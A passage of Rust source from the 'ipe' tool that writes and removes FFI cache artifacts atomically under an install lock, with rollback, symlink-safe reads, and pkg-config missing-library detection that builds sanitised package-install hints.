        let mut options = std::fs::OpenOptions::new();
        options.read(true).write(true).create(true).truncate(false);
        #[cfg(windows)]
        std::os::windows::fs::OpenOptionsExt::custom_flags(
            &mut options,
            FILE_FLAG_OPEN_REPARSE_POINT,
        );
        let held = options.open(self.dir.join(INSTALL_LOCK_NAME))?;
        lock_within(&held, wait)?;
        Ok(InstallLock { _held: held })
    }

    /// Write `contents` to a new temporary sibling of the entry `name`, returning the sibling's name; a failed write leaves no sibling.
    fn stage(&self, name: &str, contents: &str) -> std::io::Result<String> {
        use std::io::Write as _;
        let temp = temp_name(name);
        let mut file = std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(self.dir.join(&temp))?;
        match file.write_all(contents.as_bytes()) {
            Ok(()) => Ok(temp),
            Err(e) => {
                drop(file);
                self.discard(&temp);
                Err(e)
            }
        }
    }

    /// Rename the staged sibling `temp` over the entry `name`; a failed rename removes the sibling.
    fn commit(&self, temp: &str, name: &str) -> std::io::Result<()> {
        let renamed = std::fs::rename(self.dir.join(temp), self.dir.join(name));
        if renamed.is_err() {
            self.discard(temp);
        }
        renamed
    }

    /// Remove the staged sibling `temp`, best effort.
    fn discard(&self, temp: &str) {
        let _ = std::fs::remove_file(self.dir.join(temp));
    }

    /// Keep the regular file at the entry `name` aside under a new temporary sibling, returning the sibling's name.
    ///
    /// The sibling is a second link to the same file, so the entry stays in
    /// place until a commit replaces it and [`PendingCacheChange`] can rename the
    /// sibling back. `None` when no regular file is there: a link or other
    /// entry is no artifact to restore.
    fn backup(&self, name: &str) -> std::io::Result<Option<String>> {
        match std::fs::symlink_metadata(self.dir.join(name)) {
            Ok(meta) if meta.file_type().is_file() => {}
            Ok(_) => return Ok(None),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
            Err(e) => return Err(e),
        }
        let kept = temp_name(name);
        match std::fs::hard_link(self.dir.join(name), self.dir.join(&kept)) {
            Ok(()) => {}
            // Left by a dead process that ran under this pid: the name is this call's alone.
            Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => {
                std::fs::remove_file(self.dir.join(&kept))?;
                std::fs::hard_link(self.dir.join(name), self.dir.join(&kept))?;
            }
            Err(e) => return Err(e),
        }
        Ok(Some(kept))
    }

    /// Rename the kept sibling `kept` back over the entry `name`.
    fn restore(&self, kept: &str, name: &str) -> std::io::Result<()> {
        std::fs::rename(self.dir.join(kept), self.dir.join(name))
    }

    /// Refuse the entry `name` when it is a directory, which no rename can replace; any other entry, or none, passes.
    fn judge_replaceable(&self, name: &str) -> std::io::Result<()> {
        match std::fs::symlink_metadata(self.dir.join(name)) {
            Ok(meta) if meta.file_type().is_dir() => Err(std::io::ErrorKind::IsADirectory.into()),
            Ok(_) => Ok(()),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(()),
            Err(e) => Err(e),
        }
    }

    /// The text of the regular file `name`, never through a link; `None` when no regular file is there.
    ///
    /// A link or other non-regular entry holds no record and reads as `None`;
    /// a directory, which no rename can replace, is an `IsADirectory` error;
    /// a text past [`OCCUPANT_PROBE_CAP`] bytes is an `InvalidData` error.
    ///
    /// The entry is opened first and its handle judged, so what is judged is
    /// what is read; on Windows the open names a link or junction itself.
    fn read(&self, name: &str) -> std::io::Result<Option<String>> {
        let mut options = std::fs::OpenOptions::new();
        options.read(true);
        #[cfg(windows)]
        std::os::windows::fs::OpenOptionsExt::custom_flags(
            &mut options,
            FILE_FLAG_OPEN_REPARSE_POINT | FILE_FLAG_BACKUP_SEMANTICS,
        );
        let file = match options.open(self.dir.join(name)) {
            Ok(file) => file,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
            Err(e) => return Err(e),
        };
        let kind = file.metadata()?.file_type();
        if kind.is_symlink() {
            return Ok(None);
        }
        if kind.is_dir() {
            return Err(std::io::ErrorKind::IsADirectory.into());
        }
        if !kind.is_file() {
            return Ok(None);
        }
        read_capped(file).map(Some)
    }

    /// Remove the entry `name`; an absent entry is fine.
    fn remove(&self, name: &str) -> std::io::Result<()> {
        match std::fs::remove_file(self.dir.join(name)) {
            Ok(()) => Ok(()),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(()),
            Err(e) => Err(e),
        }
    }
}

#[cfg(test)]
impl CacheDir {
    /// Replace the entry `name` with a new owner-only file holding `contents`, through a staged sibling and a rename.
    fn replace(&self, name: &str, contents: &str) -> std::io::Result<()> {
        let temp = self.stage(name, contents)?;
        self.commit(&temp, name)
    }
}

/// Why the pre-write probe refused a planned package.
enum Probe {
    /// An entry could not be judged: its reported path and the cause.
    Io(PathBuf, std::io::Error),
    /// The slug is held by another package.
    Refused(Diagnostic),
}

/// One package's seven artifacts, emitted in memory before any is written.
struct PlannedPackage {
    /// The slug the package is cached under.
    slug: FfiSlug,
    /// The artifact paths, as reported.
    paths: ArtifactPaths,
    /// Each artifact's entry name, reported path and contents, `<slug>.pkg.json` last.
    writes: [(String, PathBuf, String); 7],
}

/// A change to the FFI cache (a set of packages written, or one removed), the regular files it replaced or removed kept aside until it is kept or undone.
///
/// The cache's install lock is held for its whole life. Dropping it unkept
/// undoes it, so a change whose follow-up `package.ipe` edit failed never
/// stays half recorded.
#[must_use = "a cache change neither kept nor undone is undone when dropped"]
pub struct PendingCacheChange {
    /// The cache the change was made in.
    dir: CacheDir,
    /// The install lock, released after the change is kept or undone.
    _lock: InstallLock,
    /// Each entry placed or removed, in order, with the sibling keeping the regular file that was there.
    committed: Vec<(String, Option<String>)>,
    /// Each package's artifact paths, in the order the set named them.
    paths: Vec<ArtifactPaths>,
    /// Whether the change was kept or undone.
    settled: bool,
}

impl PendingCacheChange {
    /// Keep the change: the kept-aside files are dropped and each written package's artifact paths returned (none for a removal).
    #[must_use]
    pub fn keep(mut self) -> Vec<ArtifactPaths> {
        for kept in self.committed.iter().filter_map(|(_, kept)| kept.as_ref()) {
            self.dir.discard(kept);
        }
        self.committed.clear();
        self.settled = true;
        std::mem::take(&mut self.paths)
    }

    /// Undo the change: every entry it placed or removed is put back as it was, best effort, newest first.
    ///
    /// An entry that held a regular file gets that file back; an entry that
    /// held nothing, or a link, is removed. An entry whose file cannot be put
    /// back is removed too, so a failed undo never leaves a package recorded
    /// at the version the change wrote: an absent `<slug>.pkg.json` reads as
    /// not cached, never as the undone install.
    pub fn undo(mut self) {
        self.roll_back();
    }

    /// Put back every entry, newest first, and mark the change settled.
    fn roll_back(&mut self) {
        while let Some((name, kept)) = self.committed.pop() {
            match kept {
                Some(kept) => {
                    if self.dir.restore(&kept, &name).is_err() {
                        let _ = self.dir.remove(&name);
                        self.dir.discard(&kept);
                    }
                }
                None => {
                    let _ = self.dir.remove(&name);
                }
            }
        }
        self.settled = true;
    }
}

impl Drop for PendingCacheChange {
    fn drop(&mut self) {
        if !self.settled {
            self.roll_back();
        }
    }
}

impl std::fmt::Debug for PendingCacheChange {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("PendingCacheChange")
            .field("paths", &self.paths)
            .field("settled", &self.settled)
            .finish_non_exhaustive()
    }
}

/// The most bytes the write-time occupant probe reads of a held `<slug>.pkg.json`.
const OCCUPANT_PROBE_CAP: u64 = 4 * 1024 * 1024;

/// The text of `file`, refused as `InvalidData` past [`OCCUPANT_PROBE_CAP`] bytes.
fn read_capped(file: std::fs::File) -> std::io::Result<String> {
    use std::io::Read as _;
    let mut bytes = Vec::new();
    file.take(OCCUPANT_PROBE_CAP.saturating_add(1))
        .read_to_end(&mut bytes)?;
    if u64::try_from(bytes.len()).map_or(true, |len| len > OCCUPANT_PROBE_CAP) {
        return Err(std::io::ErrorKind::InvalidData.into());
    }
    Ok(String::from_utf8_lossy(&bytes).into_owned())
}

/// The FFI cache path relative to its project root, built one component at a time.
fn cache_rel() -> PathBuf {
    FFI_CACHE_COMPONENTS.iter().collect()
}

// IPE-RUST-AUDIT:ACCEPTED (Arthur Maciel) — compile-time `const` assertion (not a runtime panic); fails the BUILD if the FFI cache path and its components drift apart [ledger #boundary]
const _: () = assert!(rel_joins(FFI_CACHE_REL, &FFI_CACHE_COMPONENTS));

/// Whether `rel` is exactly `components` joined by `/`, each one non-empty and free of `/`.
///
/// One pass over the bytes of `rel`, consuming each component in turn.
const fn rel_joins(rel: &str, components: &[&str]) -> bool {
    let mut rest = rel.as_bytes();
    let mut parts = components;
    let mut first = true;
    while let [part, tail @ ..] = parts {
        if !first {
            match rest {
                [b'/', after @ ..] => rest = after,
                _ => return false,
            }
        }
        first = false;
        let mut name = part.as_bytes();
        if name.is_empty() {
            return false;
        }
        while let [want, name_tail @ ..] = name {
            match rest {
                [got, after @ ..] if *got == *want && *want != b'/' => rest = after,
                _ => return false,
            }
            name = name_tail;
        }
        parts = tail;
    }
    rest.is_empty() && !first
}

/// The project-local FFI artifact cache (`<project>/.ipe/cache/ffi/rust`).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct FfiCache {
    root: PathBuf,
}

impl FfiCache {
    /// The cache under a project root.
    #[must_use]
    pub fn at_project_root(project_root: &Path) -> Self {
        Self {
            root: project_root.join(cache_rel()),
        }
    }

    /// The cache directory itself.
    #[must_use]
    pub fn root(&self) -> &Path {
        &self.root
    }

    /// The project root this cache is anchored under — the jail every
    /// wrapper crate must resolve inside.
    ///
    /// # Errors
    ///
    /// [`Diagnostic::WireMalformed`] carrying
    /// [`crate::diag::WireDefect::CacheRootUnanchored`] when the cache is not
    /// at `<project>/.ipe/cache/ffi/rust`.
    pub fn project_root(&self) -> Result<&Path, Diagnostic> {
        let unanchored = || Diagnostic::WireMalformed {
            context: "FFI cache".to_owned(),
            defect: crate::diag::WireDefect::CacheRootUnanchored {
                got: self.root.to_string_lossy().into_owned(),
            },
        };
        if !self.root.ends_with(cache_rel()) {
            return Err(unanchored());
        }
        let depth = FFI_CACHE_COMPONENTS.len();
        let root = self.root.ancestors().nth(depth).ok_or_else(unanchored)?;
        Ok(if root.as_os_str().is_empty() {
            Path::new(".")
        } else {
            root
        })
    }

    /// The artifact paths for a slug.
    #[must_use]
    pub fn artifact_paths(&self, slug: &FfiSlug) -> ArtifactPaths {
        let names = ArtifactNames::for_slug(slug);
        ArtifactPaths {
            ipei: self.root.join(names.ipei),
            kernel_json: self.root.join(names.kernel_json),
            bindings: self.root.join(names.bindings),
            coverage: self.root.join(names.coverage),
            interface: self.root.join(names.interface),
            consumer: self.root.join(names.consumer),
            pkg_json: self.root.join(names.pkg_json),
        }
    }

    /// Emit and write all artifacts for a validated package (see [`FfiCache::write_packages`]).
    ///
    /// # Errors
    ///
    /// As [`FfiCache::write_packages`].
    pub fn write_package(
        &self,
        pkg: &PkgInfo,
        inspection_json: &str,
    ) -> Result<ArtifactPaths, Diagnostic> {
        self.write_packages(&[(pkg, inspection_json)])?
            .pop()
            .ok_or_else(|| Diagnostic::ArtifactIo {
                path: self.root.to_string_lossy().into_owned(),
                detail: "no artifact was written".to_owned(),
            })
    }

    /// Emit and write every artifact of a set of validated packages, all of them or none.
    ///
    /// Each `inspection_json` is the raw inspector wire text that decoded into
    /// its package; it is persisted as `<slug>.pkg.json`, the sole source
    /// `load_catalog_from` re-derives the whole consumer-side view from through
    /// the validated decode gate. The other six artifacts are debug/watch
    /// projections the loader never trusts.
    ///
    /// Every refusal is decided before the first write: each slug is derived
    /// and must be distinct within the set, every artifact is emitted in
    /// memory, and under the install lock every slug's occupant is probed (a
    /// slug another package holds is refused, never overwritten) and every
    /// artifact entry is judged replaceable (a directory there is refused).
    /// Every artifact is then staged as a temporary sibling, a failed stage
    /// removing every staged one, and only then renamed into place, each
    /// package's `<slug>.pkg.json` last, the regular file each one replaces
    /// first kept aside as a second link. A rename that still fails puts every
    /// entry already placed back as it was (an earlier install of a slug in the
    /// set is restored, never removed), so no package is left half-written.
    ///
    /// Each level of the cache is opened, or created owner-only, beneath the
    /// project root without following a link (see [`CacheDir`]).
    ///
    /// # Errors
    ///
    /// `IPE-F4412` naming a cache level that is a link or not a directory, the
    /// first path that could not be judged, staged or renamed, or the cache
    /// root when another install holds the install lock past
    /// [`INSTALL_LOCK_WAIT`]; a wire-defect diagnostic when the cache is not
    /// anchored at a project root; `IPE-F4416` when a package name folds to no
    /// legal slug, when two packages of the set fold to one slug, or when
    /// another package already holds a slug or its occupant's inspection
    /// document does not decode.
    pub fn write_packages(
        &self,
        packages: &[(&PkgInfo, &str)],
    ) -> Result<Vec<ArtifactPaths>, Diagnostic> {
        Ok(self.write_pending(packages)?.keep())
    }

    /// Write every artifact of a set of validated packages as [`FfiCache::write_packages`] does, keeping what they replaced aside until the returned install is kept or undone.
    ///
    /// The install lock is held until then, so the caller can make a second
    /// change (a `package.ipe` edit) and undo the whole install when that
    /// change fails.
    ///
    /// # Errors
    ///
    /// As [`FfiCache::write_packages`].
    pub fn write_pending(
        &self,
        packages: &[(&PkgInfo, &str)],
    ) -> Result<PendingCacheChange, Diagnostic> {
        self.write_pending_with(packages, CacheDir::commit)
    }

    /// [`FfiCache::write_pending`], each staged sibling renamed into place through `commit`.
    fn write_pending_with<C>(
        &self,
        packages: &[(&PkgInfo, &str)],
        mut commit: C,
    ) -> Result<PendingCacheChange, Diagnostic>
    where
        C: FnMut(&CacheDir, &str, &str) -> std::io::Result<()>,
    {
        let io_err = |path: &Path, e: &std::io::Error| Diagnostic::ArtifactIo {
            path: path.to_string_lossy().into_owned(),
            detail: e.to_string(),
        };
        let level_err = |e: LevelError| io_err(&e.path, &e.source);
        let mut planned: Vec<PlannedPackage> = Vec::with_capacity(packages.len());
        let mut holders: BTreeMap<FfiSlug, &str> = BTreeMap::new();
        for (pkg, inspection_json) in packages {
            let slug = FfiSlug::of(pkg.name_pkg()).map_err(|defect| Diagnostic::SlugRefused {
                name: pkg.name().to_owned(),
                defect,
            })?;
            if let Some(first) = holders.insert(slug.clone(), pkg.name()) {
                return Err(Diagnostic::SlugCollision {
                    slug: slug.as_str().to_owned(),
                    installed: Some(first.to_owned()),
                    incoming: pkg.name().to_owned(),
                });
            }
            planned.push(self.plan_package(slug, pkg, inspection_json)?);
        }
        let dir = CacheDir::open(self.project_root()?, true)
            .map_err(level_err)?
            .ok_or_else(|| io_err(&self.root, &std::io::ErrorKind::NotFound.into()))?;
        let lock = dir
            .lock(INSTALL_LOCK_WAIT)
            .map_err(|e| io_err(&self.root, &e))?;
        for (plan, (pkg, _)) in planned.iter().zip(packages) {
            Self::probe_occupant(&dir, plan, pkg).map_err(|e| match e {
                Probe::Io(path, e) => io_err(&path, &e),
                Probe::Refused(diag) => diag,
            })?;
        }
        let mut staged: Vec<(String, String, PathBuf)> = Vec::new();
        for plan in &planned {
            for (name, path, contents) in &plan.writes {
                match dir.stage(name, contents) {
                    Ok(temp) => staged.push((temp, name.clone(), path.clone())),
                    Err(e) => {
                        for (temp, _, _) in &staged {
                            dir.discard(temp);
                        }
                        return Err(io_err(path, &e));
                    }
                }
            }
        }
        let mut install = PendingCacheChange {
            dir,
            _lock: lock,
            committed: Vec::new(),
            paths: Vec::new(),
            settled: false,
        };
        let mut pending = staged.into_iter();
        while let Some((temp, name, path)) = pending.next() {
            let placed = install.dir.backup(&name).and_then(|kept| {
                commit(&install.dir, &temp, &name)
                    .map(|()| kept.clone())
                    .inspect_err(|_| {
                        if let Some(kept) = &kept {
                            install.dir.discard(kept);
                        }
                    })
            });
            match placed {
                Ok(kept) => install.committed.push((name, kept)),
                Err(e) => {
                    install.dir.discard(&temp);
                    for (rest, _, _) in pending {
                        install.dir.discard(&rest);
                    }
                    install.undo();
                    return Err(io_err(&path, &e));
                }
            }
        }
        install.paths = planned.into_iter().map(|plan| plan.paths).collect();
        Ok(install)
    }

    /// Emit one package's seven artifacts in memory, `<slug>.pkg.json` last.
    fn plan_package(
        &self,
        slug: FfiSlug,
        pkg: &PkgInfo,
        inspection_json: &str,
    ) -> Result<PlannedPackage, Diagnostic> {
        let names = ArtifactNames::for_slug(&slug);
        let paths = self.artifact_paths(&slug);
        let iface = crate::interface::crate_interface(pkg);
        let consumer_json = emit_consumer_json(pkg, &iface, self)?;
        let writes = [
            (
                names.ipei,
                paths.ipei.clone(),
                crate::emit::emit_ipei(pkg, &iface.transparent_types),
            ),
            (
                names.kernel_json,
                paths.kernel_json.clone(),
                crate::emit::emit_kernel_json(pkg),
            ),
            (
                names.bindings,
                paths.bindings.clone(),
                crate::bindings::emit_bindings(pkg),
            ),
            (
                names.coverage,
                paths.coverage.clone(),
                emit_coverage(pkg, &iface.skipped),
            ),
            (names.interface, paths.interface.clone(), iface.source),
            (names.consumer, paths.consumer.clone(), consumer_json),
            (
                names.pkg_json,
                paths.pkg_json.clone(),
                inspection_json.to_owned(),
            ),
        ];
        Ok(PlannedPackage {
            slug,
            paths,
            writes,
        })
    }

    /// Refuse a planned package whose slug another package holds, or whose artifact entry no rename can replace.
    ///
    /// The occupant probe reads the exact `<slug>.pkg.json` the commit
    /// replaces; a link there is no package's record, so the rename replaces
    /// the link itself, never writing through it.
    fn probe_occupant(dir: &CacheDir, plan: &PlannedPackage, pkg: &PkgInfo) -> Result<(), Probe> {
        for (name, path, _) in &plan.writes {
            dir.judge_replaceable(name)
                .map_err(|e| Probe::Io(path.clone(), e))?;
        }
        let occupant = dir
            .read(&ArtifactNames::for_slug(&plan.slug).pkg_json)
            .map_err(|e| Probe::Io(plan.paths.pkg_json.clone(), e))?;
        if let Some(occupant) = occupant {
            let installed = PkgInfo::decode_json(&occupant)
                .ok()
                .map(|held| held.name().to_owned());
            if installed.as_deref() != Some(pkg.name()) {
                return Err(Probe::Refused(Diagnostic::SlugCollision {
                    slug: plan.slug.as_str().to_owned(),
                    installed,
                    incoming: pkg.name().to_owned(),
                }));
            }
        }
        Ok(())
    }

    /// Delete a slug's artifacts (`ipe rust remove`), never through a link.
    /// Already-absent files, or an absent cache, are fine — removal is
    /// idempotent.
    ///
    /// # Errors
    ///
    /// As [`FfiCache::remove_pending`].
    pub fn remove_package(&self, slug: &FfiSlug) -> Result<(), Diagnostic> {
        if let Some(removal) = self.remove_pending(slug)? {
            let _removed: Vec<ArtifactPaths> = removal.keep();
        }
        Ok(())
    }

    /// Delete a slug's artifacts as [`FfiCache::remove_package`] does, keeping each removed regular file aside until the returned change is kept or undone; `None` when there is no cache.
    ///
    /// The install lock is held until then, so the caller can make a second
    /// change (a `package.ipe` edit) and put the package back when that change
    /// fails. A removal that fails partway puts back every entry it already
    /// removed. An entry that is a link is removed, never followed, and is not
    /// put back: a link is no artifact.
    ///
    /// # Errors
    ///
    /// `IPE-F4412` naming a cache level that is a link or not a directory, or
    /// the first artifact that exists but cannot be deleted, or the cache root
    /// when another install holds the install lock past [`INSTALL_LOCK_WAIT`];
    /// a wire-defect diagnostic when the cache is not anchored at a project root.
    pub fn remove_pending(&self, slug: &FfiSlug) -> Result<Option<PendingCacheChange>, Diagnostic> {
        let io_err = |path: &Path, e: &std::io::Error| Diagnostic::ArtifactIo {
            path: path.to_string_lossy().into_owned(),
            detail: e.to_string(),
        };
        let Some(dir) =
            CacheDir::open(self.project_root()?, false).map_err(|e| io_err(&e.path, &e.source))?
        else {
            return Ok(None);
        };
        let lock = dir
            .lock(INSTALL_LOCK_WAIT)
            .map_err(|e| io_err(&self.root, &e))?;
        let mut removal = PendingCacheChange {
            dir,
            _lock: lock,
            committed: Vec::new(),
            paths: Vec::new(),
            settled: false,
        };
        let names = ArtifactNames::for_slug(slug);
        let paths = self.artifact_paths(slug);
        for (name, path) in [
            (&names.ipei, &paths.ipei),
            (&names.kernel_json, &paths.kernel_json),
            (&names.bindings, &paths.bindings),
            (&names.coverage, &paths.coverage),
            (&names.interface, &paths.interface),
            (&names.consumer, &paths.consumer),
            (&names.pkg_json, &paths.pkg_json),
        ] {
            let removed = removal.dir.backup(name).and_then(|kept| {
                removal
                    .dir
                    .remove(name)
                    .map(|()| kept.clone())
                    .inspect_err(|_| {
                        if let Some(kept) = &kept {
                            removal.dir.discard(kept);
                        }
                    })
            });
            match removed {
                Ok(Some(kept)) => removal.committed.push((name.clone(), Some(kept))),
                Ok(None) => {}
                Err(e) => {
                    removal.undo();
                    return Err(io_err(path, &e));
                }
            }
        }
        Ok(Some(removal))
    }
}

// ── pkg-config missing-library detection ────────────────────────────────────

/// The longest `pkg-config` library name [`SysLibName::parse`] accepts.
pub const SYS_LIB_NAME_MAX_LEN: usize = 128;

/// A `pkg-config` library name in the `pkg-config` charset, safe to place in a suggested shell command.
///
/// ASCII letters, digits, and `.`, `_`, `+`, `-`, opening with a letter or
/// digit (so it never reads as a command-line option), at most
/// [`SYS_LIB_NAME_MAX_LEN`] bytes. The name is scraped from untrusted
/// build-script output and lands inside an `apt install …` line the user may
/// copy and run; a value that holds a shell metacharacter or whitespace has no
/// representation, so no install hint can carry one.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SysLibName(String);

impl SysLibName {
    /// Parse `raw`, or `None` when it falls outside the `pkg-config` charset or length bound.
    #[must_use]
    pub fn parse(raw: &str) -> Option<Self> {
        let opens_with_alphanumeric = raw
            .chars()
            .next()
            .is_some_and(|c| c.is_ascii_alphanumeric());
        let legal = opens_with_alphanumeric
            && raw.len() <= SYS_LIB_NAME_MAX_LEN
            && raw
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '+' | '-'));
        legal.then(|| Self(raw.to_owned()))
    }

    /// The parsed name.
    #[must_use]
    pub fn as_str(&self) -> &str {
        &self.0
    }
}

/// A parsed pkg-config "not found" failure: the missing system library and
/// the Rust crate whose build script reported it.
///
/// Parse-don't-validate: callers receive a typed value, never a raw string.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct MissingSystemLib {
    /// The `pkg-config` library name (e.g. `wayland-client`).
    pub system_lib: SysLibName,
    /// The Rust `-sys` crate that required it (e.g. `wayland-sys`), when the
    /// failure named one that parses as a crate name.
    pub crate_name: Option<CrateName>,
}

/// Trim and strip control characters from a name extracted out of raw build-script stderr.
///
/// An ANSI escape or other control byte carried in the raw stderr is removed
/// before the name is parsed, so the parse sees the characters a terminal
/// would show.
fn sanitize_extracted_name(raw: &str) -> String {
    TerminalLine::sanitize(raw.trim()).as_str().to_string()
}

/// Parse a missing-library failure's two names, or `None` when the library name does not parse.
fn missing_system_lib(sys_lib: &str, crate_name: Option<&str>) -> Option<MissingSystemLib> {
    Some(MissingSystemLib {
        system_lib: SysLibName::parse(&sanitize_extracted_name(sys_lib))?,
        crate_name: crate_name
            .and_then(|name| CrateName::parse(&sanitize_extracted_name(name)).ok()),
    })
}

/// The raw inspector error channel from an inspection document, best-effort.
///
/// The `--verbose` escape hatch behind the summarised [`Diagnostic`]. A document
/// that does not decode yields no lines rather than an error — verbose output is
/// advisory, never a second failure path.
#[must_use]
pub fn inspection_error_log(inspection_json: &str) -> Vec<String> {
    PkgInfo::decode_json(inspection_json).map_or_else(|_| Vec::new(), |pkg| pkg.errors().to_vec())
}

/// Scan the inspector's captured error strings for the pkg-config
/// "not found" signature and return the first match as a [`MissingSystemLib`].
///
/// Recognises two forms that appear in cargo/build-script stderr:
///
/// - The system library `<lib>` required by crate `<crate>` was not found.
/// - Package `<lib>` was not found (or not found in the pkg-config search path)
///
/// Returns `None` when no pkg-config signature is present (the failure has a
/// different cause), or when the named library does not parse as a
/// [`SysLibName`]: such a failure is summarised like any other, with no
/// install hint.
#[must_use]
pub fn detect_missing_system_lib(errors: &[String]) -> Option<MissingSystemLib> {
    for line in errors {
        // Primary form emitted by `pkg_config` crate build scripts:
        // "The system library `<lib>` required by crate `<crate>` was not found."
        if let Some(rest) = line.strip_prefix("The system library `")
            && let Some((sys_lib, rest)) = rest.split_once("` required by crate `")
            && let Some((crate_name, _)) = rest.split_once("` was not found")
        {
            return missing_system_lib(sys_lib, Some(crate_name));
        }
        // Secondary form from pkg-config itself:
        // "Package '<lib>' was not found in the pkg-config search path."
        // or "Package '<lib>', required by 'virtual:world', not found"
        if (line.contains("was not found in the pkg-config search path")
            || (line.contains("not found") && line.starts_with("Package '")))
            && let Some(rest) = line.strip_prefix("Package '")
            && let Some((sys_lib, _)) = rest.split_once('\'')
        {
            // No crate name in this form; the caller fills it from context.
            return missing_system_lib(sys_lib, None);
        }
    }
    None
}

/// A curated map from well-known `pkg-config` library names to the
/// distribution package that provides their development files.
///
/// Single source of truth: the CLI install-hint message is derived entirely
/// from this table, so adding a row here extends coverage everywhere.
/// Format: `(pkg_config_name, debian_pkg, fedora_pkg, brew_formula)`.
/// An empty string means "same as the pkg-config name" (use the generic
/// `-dev` / `-devel` / direct formula name fallback).
const PKG_CONFIG_INSTALL_HINTS: &[(&str, &str, &str, &str)] = &[
    // Wayland
    (
        "wayland-client",
        "libwayland-dev",
        "wayland-devel",
        "wayland",
    ),
    (
        "wayland-server",
        "libwayland-dev",
        "wayland-devel",
        "wayland",
    ),
    (
        "wayland-cursor",
        "libwayland-dev",
        "wayland-devel",
        "wayland",
    ),
    ("wayland-egl", "libwayland-dev", "wayland-devel", "wayland"),
    // OpenSSL / TLS
    ("openssl", "libssl-dev", "openssl-devel", "openssl"),
    ("libssl", "libssl-dev", "openssl-devel", "openssl"),
    // D-Bus
    ("dbus-1", "libdbus-1-dev", "dbus-devel", "dbus"),
    // SQLite
    ("sqlite3", "libsqlite3-dev", "sqlite-devel", "sqlite"),
    // zlib
    ("zlib", "zlib1g-dev", "zlib-devel", "zlib"),
    // libpng
    ("libpng", "libpng-dev", "libpng-devel", "libpng"),
    // libjpeg
    ("libjpeg", "libjpeg-dev", "libjpeg-devel", "jpeg"),
    // freetype
    ("freetype2", "libfreetype-dev", "freetype-devel", "freetype"),
    // fontconfig
    (
        "fontconfig",
        "libfontconfig-dev",
        "fontconfig-devel",
        "fontconfig",
    ),
    // X11 / XCB
    ("x11", "libx11-dev", "libX11-devel", "libx11"),
    ("xcb", "libxcb-dev", "libxcb-devel", "libxcb"),
    (
        "xkbcommon",
        "libxkbcommon-dev",
        "libxkbcommon-devel",
        "libxkbcommon",
    ),
    // GTK
    ("gtk+-3.0", "libgtk-3-dev", "gtk3-devel", "gtk+3"),
    ("gtk4", "libgtk-4-dev", "gtk4-devel", "gtk4"),
    // GLib / GObject
    ("glib-2.0", "libglib2.0-dev", "glib2-devel", "glib"),
    // Vulkan
    (
        "vulkan",
        "libvulkan-dev",
        "vulkan-headers",
        "vulkan-headers",
    ),
    // libcurl
    ("libcurl", "libcurl4-openssl-dev", "libcurl-devel", "curl"),
    // libudev
    ("libudev", "libudev-dev", "systemd-devel", ""),
    // alsa
    ("alsa", "libasound2-dev", "alsa-lib-devel", ""),
    // pipewire
    (
        "libpipewire-0.3",
        "libpipewire-0.3-dev",
        "pipewire-devel",
        "pipewire",
    ),
];

/// Build a human-readable install hint for a `pkg-config` library name.
///
/// Looks up `sys_lib` in the curated table first; falls back to a generic
/// "install the `-dev` package that provides `<lib>.pc`" message when the
/// library is not in the table. Only a parsed [`SysLibName`] reaches the
/// suggested command.
#[must_use]
pub fn install_hint_for(sys_lib: &SysLibName) -> String {
    let sys_lib = sys_lib.as_str();
    for &(key, deb, fed, brew) in PKG_CONFIG_INSTALL_HINTS {
        if key == sys_lib {
            let mut parts: Vec<String> = Vec::new();
            if !deb.is_empty() {
                parts.push(format!("Debian/Ubuntu: `apt install {deb}`"));
            }
            if !fed.is_empty() {
                parts.push(format!("Fedora/RHEL: `dnf install {fed}`"));
            }
            if !brew.is_empty() {
                parts.push(format!("macOS: `brew install {brew}`"));
            }
            if parts.is_empty() {
                break;
            }
            return parts.join("; ");
        }
    }
    format!(
        "install the `-dev` / `-devel` package that provides `{sys_lib}.pc` \
         (e.g. Debian/Ubuntu: `apt install lib{sys_lib}-dev`)"
    )
}

/// Strip ANSI escape sequences, control characters, and hiding or reordering
/// format characters from a foreign string (rustc/build-script stderr) before
/// interpolating it into a diagnostic, keeping it on one line.
///
/// A length-capped but un-stripped foreign string can carry terminal control
/// codes that forge markup or corrupt a structured output consumer. The value
/// is shown inline, so it is parsed into one [`TerminalLine`].
fn strip_foreign_str(s: &str) -> String {
    TerminalLine::sanitize(s).as_str().to_owned()
}

/// Summarise the raw inspector error strings into a short human-readable
/// message for the `--verbose`-less case.
///
/// Keeps at most a few lines of context from the raw log. The full log is
/// available under `--verbose` (the CLI layer adds that escape hatch around
/// the call site).
#[must_use]
pub fn summarise_inspector_errors(errors: &[String]) -> String {
    // Look for the first `error[` or `error:` line from rustc/cargo — that is
    // the root-cause line, not the noise of `cargo:rerun-if-env-changed=…`.
    let root = errors
        .iter()
        .find(|l| {
            let t = l.trim_start();
            t.starts_with("error[") || t.starts_with("error:") || t.starts_with("panicked at")
        })
        .map(String::as_str);

    root.map_or_else(
        || {
            // No recognised root-cause line: show the last non-empty error string as
            // a last resort rather than nothing.
            let raw = errors
                .iter()
                .rev()
                .find(|l| !l.trim().is_empty())
                .map_or("the inspector did not emit a diagnostic", String::as_str)
                .trim();
            strip_foreign_str(raw)
        },
        |line| {
            let line = strip_foreign_str(line.trim());
            let line = line.trim();
            // Truncate very long lines so the diagnostic stays readable. Count and
            // slice by characters, never by byte index — cargo/build-script stderr
            // carries non-ASCII (unicode identifiers, non-ASCII paths), and a byte
            // slice that lands inside a multibyte char panics.
            if line.chars().count() > 200 {
                let head: String = line.chars().take(200).collect();
                format!("{head}…")
            } else {
                line.to_owned()
            }
        },
    )
}

/// Decode one inspection document and write its artifacts — the shared
/// tail of `ipe rust add` and `ipe rust install`.
///
/// A package whose inspector error channel is non-empty is refused: an
/// unusable inspection must never seed a cache. The error is parsed at the
/// boundary: a pkg-config missing-library signature becomes a typed
/// [`Diagnostic::SystemLibraryNotFound`] carrying an actionable install hint;
/// all other failures become a summarised [`Diagnostic::WireMalformed`].
///
